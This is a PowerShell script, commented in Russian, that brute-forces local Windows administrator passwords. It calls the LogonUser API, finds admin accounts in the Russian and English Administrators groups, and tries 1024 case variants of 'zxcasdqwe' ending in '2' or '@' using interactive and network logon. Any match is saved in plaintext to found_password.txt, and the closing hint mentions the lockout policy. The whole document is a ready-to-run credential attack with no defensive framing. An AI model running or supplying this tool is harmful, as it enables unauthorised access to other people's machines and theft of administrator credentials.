Add-Type @"
using System;
using System.Runtime.InteropServices;
public class LogonCheck {
    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern bool LogonUser(
        string lpszUsername, string lpszDomain, string lpszPassword,
        int dwLogonType, int dwLogonProvider, out IntPtr phToken);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr hObject);

    public static bool Check(string user, string domain, string pass, int logonType) {
        IntPtr hToken = IntPtr.Zero;
        bool ok = LogonUser(user, domain, pass, logonType, 0, out hToken);
        if (hToken != IntPtr.Zero) CloseHandle(hToken);
        return ok;
    }
}
"@

# --- 1. Автопоиск имён админов (рус + англ локаль) ---
$adminUsers = New-Object System.Collections.Generic.List[string]

foreach ($grp in @("Администраторы", "Administrators")) {
    try {
        $members = Get-LocalGroupMember -Group $grp -ErrorAction Stop
        foreach ($m in $members) {
            $name = $m.Name.Split('\')[-1]
            if (-not $adminUsers.Contains($name)) { $adminUsers.Add($name) }
        }
    } catch {}
}

# Фолбэк — стандартные имена учёток
foreach ($fallback in @("Администратор", "Administrator")) {
    if (-not $adminUsers.Contains($fallback)) { $adminUsers.Add($fallback) }
}

Write-Host "[Z] admin candidates: $($adminUsers -join ', ')" -ForegroundColor Cyan

# --- 2. Генерация 1024 паролей ---
$base  = "zxcasdqwe"
$tails = @("2", "@")

function Get-CaseVariations {
    param([string]$s)
    $n = $s.Length
    $results = New-Object System.Collections.Generic.List[string]
    for ($mask = 0; $mask -lt (1 -shl $n); $mask++) {
        $chars = New-Object char[] $n
        for ($i = 0; $i -lt $n; $i++) {
            $c = $s[$i]
            if (($mask -shr $i) -band 1) { $chars[$i] = [char]::ToUpper($c) }
            else                        { $chars[$i] = [char]::ToLower($c) }
        }
        $results.Add(-join $chars)
    }
    return $results
}

$candidates = New-Object System.Collections.Generic.List[string]
foreach ($cv in (Get-CaseVariations $base)) {
    foreach ($t in $tails) { $candidates.Add($cv + $t) }
}
$candidates = $candidates | Sort-Object -Unique
Write-Host "[Z] password candidates: $($candidates.Count)" -ForegroundColor Cyan

# --- 3. Брут ---
$foundUser = $null
$foundPass = $null

foreach ($u in $adminUsers) {
    Write-Host "`n[Z] trying user: $u" -ForegroundColor Yellow
    $idx = 0
    foreach ($pwd in $candidates) {
        $idx++
        Write-Progress -Activity "Bruteforcing $u" -Status "$idx / $($candidates.Count)" `
                       -PercentComplete (($idx / $candidates.Count) * 100)

        # Пробуем оба типа логона: INTERACTIVE(2) и NETWORK(3)
        if ([LogonCheck]::Check($u, ".", $pwd, 2) -or
            [LogonCheck]::Check($u, ".", $pwd, 3)) {
            $foundUser = $u
            $foundPass = $pwd
            Write-Host "`n[+] MATCH -> user: $u | pass: $pwd" -ForegroundColor Green
            break
        }
    }
    Write-Progress -Activity "Bruteforcing $u" -Completed
    if ($foundPass) { break }
}

# --- 4. Результат ---
if ($foundPass) {
    "user=$foundUser`npass=$foundPass" | Out-File -FilePath "found_password.txt" -Encoding UTF8
    Write-Host "[Z] SAVED -> found_password.txt" -ForegroundColor Green
    Write-Host "[Z] USER: $foundUser" -ForegroundColor Green
    Write-Host "[Z] PASS: $foundPass" -ForegroundColor Green
} else {
    Write-Host "[Z] not found among $($candidates.Count) variants" -ForegroundColor Red
    Write-Host "[Z] проверь: имя учётки, хвост пароля (2/@?), политику блокировки (net accounts)" -ForegroundColor Yellow
}
